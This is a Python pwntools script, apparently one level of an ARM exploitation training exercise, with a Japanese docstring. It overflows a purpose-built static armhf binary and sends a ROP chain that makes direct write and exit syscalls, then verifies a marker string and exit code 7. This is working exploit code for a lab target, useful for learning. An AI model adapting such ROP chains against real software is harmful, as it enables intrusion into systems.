"""静的リンクの題材で syscall を ROP で直接叩く（Lv20）。

題材は `hello_armhf_static`（`-static -no-pie`、libc を静的に取り込む）。
関数を呼ばずに **syscall を直接**積む。ガジェットは `gadgets_armhf.S` に置いた:

  - `armhf_pop_syscall` … `pop {r0, r1, r2, r7, pc}`（引数と syscall 番号をまとめて積む）
  - `armhf_svc_continue` … `svc #0 ; pop {r0, r7, pc}`（撃ってからチェーンを続ける）
  - `armhf_msg_lv20` … 出力の証拠にする文字列（バイナリ内なので固定アドレスで指せる）

チェーン: `write(1, "PWNED_ARMHF_LV20", 16)` → `exit(7)`。

**ARM の ROP で多段が組める理由**: 関数へ `pop {…, pc}` で「飛ぶ」と `lr` が汚れて
戻れないが、`svc #0` を使うチェーンは `lr` を必要としない。Lv4 で多段が組めなかった
制約を、静的リンクでは syscall 直叩きで回避している。
"""
from .common import *

from . import marker as stage_marker

MARKER = stage_marker(20).encode()
__NR_WRITE = 4
__NR_EXIT = 1
OUT_TAIL = 200


def run() -> bool:
    from pwn import ELF

    elf = ELF(binary("hello_armhf_static"), checksec=False)
    try:
        pop = elf.symbols["armhf_pop_syscall"]
        svc = elf.symbols["armhf_svc_continue"]
        msg = elf.symbols["armhf_msg_lv20"]
    except KeyError as e:
        log.failure(f"ガジェットが無い（make armhf で作り直すこと）: {e}")
        return False
    log.info(f"pop={pop:#x} svc={svc:#x} msg={msg:#x}")

    for name, addr in (("pop", pop), ("svc", svc), ("msg", msg)):
        if not clean_addr(addr):
            log.failure(f"{name} のアドレス {addr:#x} が空白を含む（scanf で切れる）")
            return False

    chain = flat_arch(
        b"A" * OFF_PC,
        p32(pop), p32(1), p32(msg), p32(len(MARKER)), p32(__NR_WRITE),  # write(1, msg, len)
        p32(svc),
        p32(7), p32(__NR_EXIT),                                         # exit(7)
        p32(svc),
    )
    io = spawn("hello_armhf_static")
    io.sendline(chain)
    io.shutdown("send")
    out = io.recvall(timeout=8)
    rc = io.poll()
    io.close()

    if MARKER not in out or rc != 7:
        log.failure(f"write/exit が効いていない（rc={rc}）: {out[-OUT_TAIL:]!r}")
        return False
    log.info(f"write で marker が出て exit(7) した（rc={rc}）")
    print(MARKER.decode())
    return True
